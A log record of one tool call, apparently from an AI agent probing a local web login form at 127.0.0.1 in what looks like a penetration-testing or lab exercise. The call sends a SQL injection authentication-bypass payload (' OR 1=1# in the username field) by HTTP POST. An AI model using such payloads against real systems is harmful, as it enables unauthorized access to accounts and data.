# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试MySQL #注释风格的恒真payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, expect 'Success' or different response than 'username' if # comment works","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' OR 1=1#\u0026password=anything123\u0026submit=submit","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32856/index.php"},"human_readable_thought":"测试MySQL #注释风格的恒真payload","identifier":"sqli_hash_comment_true","next_movements":[{"id":"test_hash_comment_true","op":"doing"},{"id":"test_hash_comment_false","op":"doing"}]}
```

